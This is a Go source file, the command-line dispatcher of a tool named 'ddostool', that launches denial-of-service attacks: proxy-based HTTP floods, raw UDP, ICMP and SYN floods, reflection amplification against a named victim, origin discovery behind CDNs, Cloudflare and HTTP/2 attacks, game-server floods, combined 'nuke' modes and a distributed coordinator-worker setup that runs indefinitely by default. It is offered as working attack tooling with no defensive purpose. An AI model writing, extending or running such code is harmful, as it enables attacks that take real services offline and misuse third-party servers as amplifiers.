// Cr. Vanterion
package main

import (
	"context"
	"fmt"
	"os"
	"strconv"
	"strings"

	"ddostool/internal/amp"
	"ddostool/internal/distributed"
	"ddostool/internal/flood"
	"ddostool/internal/preset"
	"ddostool/internal/raw"
	"ddostool/internal/stats"
	"ddostool/internal/util"
)

const DefaultDuration = 0

func ensureProxiesCLI() ([]string, bool) {
	lines := util.LoadLines("proxy.txt")
	if len(lines) > 0 {
		return lines, true
	}
	fmt.Println("  " + clr(YLW, "⚠ proxy.txt empty — auto-harvesting (~10-15s)..."))
	fmt.Println()
	runWithProgress("auto-harvest", &stats.Job{}, 0, func(ctx context.Context, st *stats.Job) error {
		return harvestRun(ctx, "proxy.txt", st)
	})
	lines = util.LoadLines("proxy.txt")
	if len(lines) == 0 {
		fmt.Println("  " + clr(RED, "✗ auto-harvest found 0 working proxies"))
		return nil, false
	}
	fmt.Printf("  %s proxies: %d\n", clr(GRN, "✓"), len(lines))
	return lines, true
}

func dispatch(args []string) {
	preset.Init()
	if len(args) == 0 {
		menuLoop()
		return
	}
	cmd := strings.ToLower(args[0])
	rest := args[1:]
	if m := util.ArgFlag(rest, "--mode", ""); m != "" {
		if !preset.Set(m) {
			fmt.Printf("  %s unknown mode: %s (save|mid|high|final|super|ultra)\n", clr(RED, "✗"), m)
			os.Exit(1)
		}
	}
	filtered := make([]string, 0, len(rest))
	skip := false
	for _, a := range rest {
		if skip {
			skip = false
			continue
		}
		if a == "--mode" {
			skip = true
			continue
		}
		filtered = append(filtered, a)
	}
	rest = filtered
	pos := util.Positional(rest)

	banner()
	modeLine()

	switch cmd {
	case "help", "-h", "--help":
		printUsage()
	case "main", "menu", "tui":
		menuLoop()
	case "flood":
		if len(pos) < 1 {
			fmt.Println("  usage: flood <url>")
			return
		}
		pfile := util.ArgFlag(rest, "--proxies", "proxy.txt")
		var lines []string
		if pfile == "proxy.txt" {
			var ok bool
			lines, ok = ensureProxiesCLI()
			if !ok {
				return
			}
		} else {
			lines = util.LoadLines(pfile)
			if len(lines) == 0 {
				fmt.Println("  " + clr(RED, "✗ no proxies in "+pfile))
				return
			}
		}
		r := flood.NewRunner(pos[0], lines)
		if len(r.Proxies) == 0 {
			fmt.Println("  " + clr(RED, "✗ no valid proxies"))
			return
		}
		dur := util.ArgInt(rest, "--dur", DefaultDuration)
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress("flood", &stats.Job{}, dur, r.Run)
	case "udp", "icmp", "ack", "stomp", "tcpsyn", "tcpsplit", "tcpoverlap":
		if len(pos) < 2 {
			fmt.Printf("  usage: %s <ip> <port>\n", cmd)
			return
		}
		port, err := strconv.Atoi(pos[1])
		if err != nil || port < 1 || port > 65535 {
			fmt.Println("  " + clr(RED, "✗ bad port"))
			return
		}
		dur := util.ArgInt(rest, "--dur", DefaultDuration)
		thr := preset.Current.Threads
		if cmd == "stomp" {
			thr *= 2
		}
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress(cmd, &stats.Job{}, dur, func(ctx context.Context, st *stats.Job) error {
			return raw.RunAttack(ctx, cmd, pos[0], port, dur, thr, st)
		})
	case "amp":
		if len(pos) < 3 {
			fmt.Println("  usage: amp <vec> <refl> <victim>")
			return
		}
		vec, reflArg, victim := pos[0], pos[1], pos[2]
		dur := util.ArgInt(rest, "--dur", DefaultDuration)
		var refl []string
		if strings.Contains(reflArg, ",") {
			refl = strings.Split(reflArg, ",")
		} else {
			refl = util.LoadLines(reflArg)
		}
		if len(refl) == 0 {
			fmt.Println("  " + clr(RED, "✗ no reflectors"))
			return
		}
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		thr := preset.Current.Threads
		runWithProgress("amp-"+vec, &stats.Job{}, dur, func(ctx context.Context, st *stats.Job) error {
			return amp.Run(ctx, vec, refl, victim, dur, thr, st)
		})
	case "scan":
		if len(pos) < 1 {
			fmt.Println("  usage: scan <vec>")
			return
		}
		vec := pos[0]
		count := util.ArgInt(rest, "--count", 20)
		out := util.ArgFlag(rest, "--out", vec+"_open.txt")
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress("scan-"+vec, &stats.Job{}, 0, func(ctx context.Context, st *stats.Job) error {
			return amp.Scan(ctx, vec, count, out, st)
		})
	case "harvest":
		out := util.ArgFlag(rest, "--out", "proxy.txt")
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress("harvest", &stats.Job{}, 0, func(ctx context.Context, st *stats.Job) error {
			return harvestRun(ctx, out, st)
		})
	case "origin":
		if len(pos) < 1 {
			fmt.Println("  usage: origin <domain> [--amp]")
			return
		}
		domain := pos[0]
		vec := util.ArgFlag(rest, "--vector", "memcached")
		dur := util.ArgInt(rest, "--dur", DefaultDuration)
		reflFile := util.ArgFlag(rest, "--reflectors", vec+"_open.txt")
		fireAmp := util.HasFlag(rest, "--amp")
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		thr := preset.Current.Threads
		runWithProgress("origin", &stats.Job{}, dur, func(ctx context.Context, st *stats.Job) error {
			return originRun(ctx, domain, vec, reflFile, dur, thr, fireAmp, st)
		})
	case "h2":
		if len(pos) < 1 {
			fmt.Println("  usage: h2 <host> [port]")
			return
		}
		port := "443"
		if len(pos) > 1 {
			port = pos[1]
		}
		dur := util.ArgInt(rest, "--dur", DefaultDuration)
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress("h2", &stats.Job{}, dur, func(ctx context.Context, st *stats.Job) error {
			return h2Run(ctx, pos[0], port, dur, st)
		})
	case "vse":
		if len(pos) < 1 {
			fmt.Println("  usage: vse <ip> [port]")
			return
		}
		port := "27015"
		if len(pos) > 1 {
			port = pos[1]
		}
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress("vse", &stats.Job{}, 0, func(ctx context.Context, st *stats.Job) error {
			return vseRun(ctx, pos[0], port, st)
		})
	case "cf":
		if len(pos) < 1 {
			fmt.Println("  usage: cf <url>")
			return
		}
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress("cf", &stats.Job{}, 0, func(ctx context.Context, st *stats.Job) error {
			return cfRun(ctx, pos[0], st)
		})
	case "nuke":
		if len(pos) < 1 {
			fmt.Println("  usage: nuke <target> [port]")
			return
		}
		port := 80
		if len(pos) > 1 {
			if p, err := strconv.Atoi(pos[1]); err == nil {
				port = p
			}
		}
		dur := util.ArgInt(rest, "--dur", DefaultDuration)
		if !isIPAddr(pos[0]) {
			if _, ok := ensureProxiesCLI(); !ok {
				return
			}
		}
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress("NUKE", &stats.Job{}, dur, func(ctx context.Context, st *stats.Job) error {
			return runNuke(ctx, pos[0], port, dur, st)
		})
	case "nuke-super", "nukesuper", "ultra":
		if len(pos) < 1 {
			fmt.Println("  usage: nuke-super <target> [port]")
			return
		}
		port := 80
		if len(pos) > 1 {
			if p, err := strconv.Atoi(pos[1]); err == nil {
				port = p
			}
		}
		dur := util.ArgInt(rest, "--dur", DefaultDuration)
		if !isIPAddr(pos[0]) {
			if _, ok := ensureProxiesCLI(); !ok {
				return
			}
		}
		if !confirmAuto(rest) {
			fmt.Println("  " + clr(YLW, "cancelled"))
			return
		}
		runWithProgress("NUKE-ULTRA", &stats.Job{}, dur, func(ctx context.Context, st *stats.Job) error {
			return runNukeSuper(ctx, pos[0], port, dur, st)
		})
	case "distributed", "coord":
		screenDistributed()
	case "worker":
		if len(pos) < 1 {
			fmt.Println("  usage: worker <coord-addr:port>")
			return
		}
		if err := distributed.RunWorker(pos[0]); err != nil {
			fmt.Println("  " + clr(RED, "✗ "+err.Error()))
		}
	default:
		fmt.Println("  " + clr(RED, "unknown command: "+cmd))
		printUsage()
	}
}

func printUsage() {
	fmt.Println(clr(CYN, "  USAGE:"))
	fmt.Println("    " + clr(WHT, "ddostool") + clr(GRY, "                                          open menu"))
	fmt.Println("    " + clr(WHT, "ddostool nuke <target> [port] [--mode final] [--yes]"))
	fmt.Println("    " + clr(WHT, "ddostool nuke-super <target> [port] [--mode ultra] [--yes]"))
	fmt.Println("    " + clr(WHT, "ddostool flood <url> [--mode mid] [--yes]"))
	fmt.Println("    " + clr(WHT, "ddostool amp <vec> <refl> <victim> [--mode high] [--yes]"))
	fmt.Println("    " + clr(WHT, "ddostool scan <vec> --count 20 --out dns_open.txt --yes"))
	fmt.Println("    " + clr(WHT, "ddostool harvest --out proxy.txt --yes"))
	fmt.Println("    " + clr(WHT, "ddostool distributed") + clr(GRY, "                         coordinator"))
	fmt.Println("    " + clr(WHT, "ddostool worker <coord-ip:9000>") + clr(GRY, "                 join coordinator"))
	fmt.Println()
	fmt.Println(clr(GRY, "  modes: save | mid | high | final | super | ultra"))
	fmt.Println(clr(GRY, "  default: runs forever until Alt+F4"))
	fmt.Println(clr(GRY, "  --dur N : stop after N seconds  (optional)"))
	fmt.Println(clr(GRY, "  --yes   : skip confirm"))
	fmt.Println(clr(GRY, "  flood/nuke URL auto-harvests proxies if proxy.txt is empty"))
	fmt.Println()
}
